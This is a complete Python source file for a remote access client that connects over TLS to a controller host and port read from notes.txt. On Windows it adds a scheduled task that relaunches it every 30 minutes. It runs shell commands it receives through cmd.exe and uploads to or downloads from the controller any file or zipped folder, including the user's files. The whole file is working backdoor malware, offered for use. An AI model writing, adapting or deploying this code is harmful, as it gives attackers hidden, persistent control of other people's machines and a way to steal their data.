import getpass
import json
import os
import platform
import socket
import ssl
import subprocess
import time
import traceback
import zipfile
from random import randint
from threading import Thread

def win_client():
    if 'win' in platform.system().lower():
        return True
    return False


def linux_client():
    if 'linux' in platform.system().lower():
        return True
    return False


def osx_client():
    if 'darwin' in platform.system().lower():
        return True
    return False

CURRENT_FILE_DIRECTORY = os.path.dirname(os.path.realpath(__file__)) + "/"

with open(CURRENT_FILE_DIRECTORY + "notes.txt", 'r') as f:
    notes = [line.rstrip() for line in f]

HOST = notes[0]
PORT = int(notes[1])

if win_client():
    tmp_dir = 'C:/Windows/Temp/'
else:
    tmp_dir = '/tmp/'


def task_registration():
    time.sleep(5)
    runner_path = CURRENT_FILE_DIRECTORY + "runner.bat"
    vbs_path = CURRENT_FILE_DIRECTORY + "bg.vbs"

    task_query_result = subprocess.run(['schtasks', '/query'], stdout=subprocess.PIPE)
    task_find_result = subprocess.run(['findstr', 'paurora*'], input=task_query_result.stdout, stdout=subprocess.PIPE)
    if task_find_result.stdout.decode().strip() == "":
        with open(CURRENT_FILE_DIRECTORY + "bg.txt", 'r') as file:
            content = file.read()
            content = content.replace("$runnerPath$", runner_path)

        with open(vbs_path, "w") as text_file:
            text_file.write(content)

        task_name = "paurora" + str(randint(0, 10000))
        subprocess.run(['schtasks', '/create', '/sc', 'DAILY', '/tn', task_name,
                        '/tr', "wscript '{}'".format(vbs_path), '/st', '00:01',
                        '/ri', '30', '/du', '24:00'])


if win_client():
    taskThread = Thread(target=task_registration)
    taskThread.start()


def mp_recvall_buffer(client, buf: bytearray, count):
    view = memoryview(buf)

    while count:
        read_bytes = client.recv_into(view, count)
        if read_bytes == 0:
            raise Exception("Connection closed")
        view = view[read_bytes:]
        count -= read_bytes


def mp_recvall(client, count: int):
    buf = bytearray(count)
    mp_recvall_buffer(client, buf, len(buf))
    return buf


def mp_receive_message(client):
    message_id = mp_receive_long(client)
    message_len = int.from_bytes(mp_recvall(client, 4), byteorder='big')

    message = mp_recvall(client, message_len)
    message = message.decode()
    message = deserialize_json(message)

    return {'id': message_id, 'message': message}


def mp_receive_long(client):
    return int.from_bytes(mp_recvall(client, 8), byteorder='big')


def mp_send_message(client, message_id, message):
    message_json = serialize_json(message)
    message_json = message_json.encode()

    message_id_bytes = int.to_bytes(message_id, 8, byteorder='big')

    message_len = len(message_json)
    message_len_bytes = int.to_bytes(message_len, 4, byteorder='big')

    client.sendall(message_id_bytes)
    client.sendall(message_len_bytes)

    client.sendall(message_json)


def run_command(command):
    process = subprocess.Popen(["cmd.exe", "/K", "chcp", "65001"], shell=True, stdout=subprocess.PIPE,
                               stdin=subprocess.PIPE, stderr=subprocess.PIPE)
    command = command + '\n'
    stdout_data = process.communicate(input=command.encode())
    subp_output = stdout_data[0].decode()
    errors = stdout_data[1].decode()

    return {"output": subp_output, "error": errors, "location": os.path.abspath(os.curdir)}


def zip_folder(foldername, target_dir):
    zipobj = zipfile.ZipFile(foldername, 'w', zipfile.ZIP_DEFLATED)
    for root, dirs, files in os.walk(target_dir):
        for file in files:
            subfolder_name = os.path.relpath(root, target_dir)
            fn = os.path.join(root, file)
            if subfolder_name == '.':
                zipobj.write(fn, file)
            else:
                zipobj.write(fn, os.path.join(subfolder_name, file))


def mp_change_dir(path):
    if os.path.exists(path):
        if os.path.isdir(path):
            os.chdir(path)
            return {"output": "", "error": "", "location": os.path.abspath(os.curdir)}
        else:
            return {"output": "", "error": "Is not a dir", "location": os.path.abspath(os.curdir)}
    else:
        return {"output": "", "error": "No dir", "location": os.path.abspath(os.curdir)}


def mp_download(path, offset):
    if os.path.isfile(path):
        send_file(path, offset)
    elif os.path.isdir(path):
        file_name = '{}.zip'.format(time.strftime("%Y%m%d_%H%M%S"))
        tmp_zip_file_path = '{}{}'.format(tmp_dir, file_name)
        zip_folder(tmp_zip_file_path, path)

        send_file(tmp_zip_file_path, offset)
        os.remove(tmp_zip_file_path)
    else:
        response = {"@type": "simpleResponse", 'content': "File does not exists"}
        mp_send_message(secure_server_conn, message_id, response)


def mp_prepare_upload(destination_path):
    try:
        with open(destination_path, "wb"):
            response = {"@type": "simpleResponse", 'content': "ready"}
            mp_send_message(secure_server_conn, message_id, response)
    except Exception as e:
        traceback.print_exc()
        error_message = str(e)
        response = {"@type": "simpleResponse", 'content': error_message}
        mp_send_message(secure_server_conn, message_id, response)


def mp_upload(destination_path):
    buffer = bytearray(1024 * 1024)

    file_size = mp_receive_long(secure_server_conn)

    try:
        with open(destination_path, "wb") as file:
            response = {"@type": "responseFollowingBytes", 'content': "success"}
            mp_send_message(secure_server_conn, message_id, response)
            bytes_len = int.to_bytes(100, 8, byteorder='big')
            secure_server_conn.sendall(bytes_len)

            last_progress = 0
            remaining = file_size
            while remaining != 0:
                bytes_to_read = min(len(buffer), remaining)
                mp_recvall_buffer(secure_server_conn, buffer, bytes_to_read)
                remaining -= bytes_to_read

                file_write_view = memoryview(buffer)
                file_write_view = file_write_view[0:bytes_to_read]

                file.write(file_write_view)

                progress = (file_size - remaining) / file_size
                diff = progress - last_progress
                if diff > 0.01:
                    last_percent = int(last_progress * 100)
                    percent = int(progress * 100)

                    percents = range(last_percent + 1, percent + 1)
                    secure_server_conn.sendall(bytearray(percents))
                    last_progress = progress

            if last_progress != 1.0:
                secure_server_conn.sendall(bytearray([100]))

    except Exception as e:
        traceback.print_exc()
        error_message = str(e)
        response = {"@type": "simpleResponse", 'content': error_message}
        mp_send_message(secure_server_conn, message_id, response)


def send_file(path, offset):
    remaining = os.path.getsize(path) - offset

    chunk_size = 1024 * 1024

    try:
        with open(path, "rb") as f:
            f.seek(offset, 1)
            response = {"@type": "responseFollowingBytes", 'content': "exists"}
            mp_send_message(secure_server_conn, message_id, response)

            bytes_len = int.to_bytes(remaining, 8, byteorder='big')
            secure_server_conn.sendall(bytes_len)

            while remaining != 0:
                bytes = f.read(min(chunk_size, remaining))
                secure_server_conn.sendall(bytes)
                remaining -= len(bytes)
    except Exception as e:
        error = str(e)
        response = {"@type": "simpleResponse", 'content': error}
        mp_send_message(secure_server_conn, message_id, response)


def serialize_json(object):
    return json.dumps(object)


def deserialize_json(jsonStr):
    return json.loads(jsonStr)


def get_user_info():
    os_name = str(platform.system())
    os_version = str(platform.release())
    uname = str(getpass.getuser())

    return {"osName": os_name, "osVersion": os_version, "username": uname, "appVersion": {"version": "0.0.0"}}


while True:
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as server_conn:
            with ssl.wrap_socket(server_conn, certfile=CURRENT_FILE_DIRECTORY + "cert.pem", ) as secure_server_conn:
                secure_server_conn.connect((HOST, PORT))

                message = {'type': 'CONNECTION_TYPE', 'content': ["core.managment.ConnectionType", 'PRIMARY'],
                           "@type": "simpleRequest", }
                mp_send_message(secure_server_conn, 32513612, message)
                print("[*] Coooooonnnnnnnected tooooooo sssssssssseerrrvveeeeerr aAaatTt {}:{}".format(HOST, PORT))
                while True:
                        msg = mp_receive_message(client=secure_server_conn)

                        message_id = msg['id']
                        message = msg['message']
                        message_type = message['type']
                        content = message['content']

                        if message_type == "OPEN_NEW_CONNECTION":
                            response = {"@type": "simpleResponse", 'content': False}
                            mp_send_message(secure_server_conn, message_id, response)
                        if message_type == "HEARTH_BEAT":
                            response = {"@type": "simpleResponse", 'content': None}
                            mp_send_message(secure_server_conn, message_id, response)
                        elif message_type == "USER_INFO":
                            response = get_user_info()
                            response = {"@type": "simpleResponse", 'content': ["core.managment.UserInfo", response]}
                            mp_send_message(secure_server_conn, message_id, response)
                        elif message_type == "SHELL":
                            command = content['command']

                            if command.startswith('cd'):
                                path = command[2:].strip()
                                response = mp_change_dir(path)
                            else:
                                response = run_command(command)

                            response = {"@type": "simpleResponse",
                                        'content': ["core.managment.ShellCommandResult", response]}
                            mp_send_message(secure_server_conn, message_id, response)

                        elif message_type == "PREPARE_UPLOAD":
                            destinationPath = content
                            mp_prepare_upload(destinationPath)
                        elif message_type == "UPLOAD":
                            destinationPath = content
                            mp_upload(destinationPath)
                        elif message_type == "DOWNLOAD":
                            destinationPath = content['path']
                            offset = content['offset']
                            mp_download(destinationPath, offset)
    except Exception as e:
        traceback.print_exc()
        print("[-] CaaaaAaAaaannnn't rreeeaaaaccccch tTtTtttHHhhhhe ssSssSsssEEEsseRRrrrrvvvveEErrr...")
        time.sleep(120)
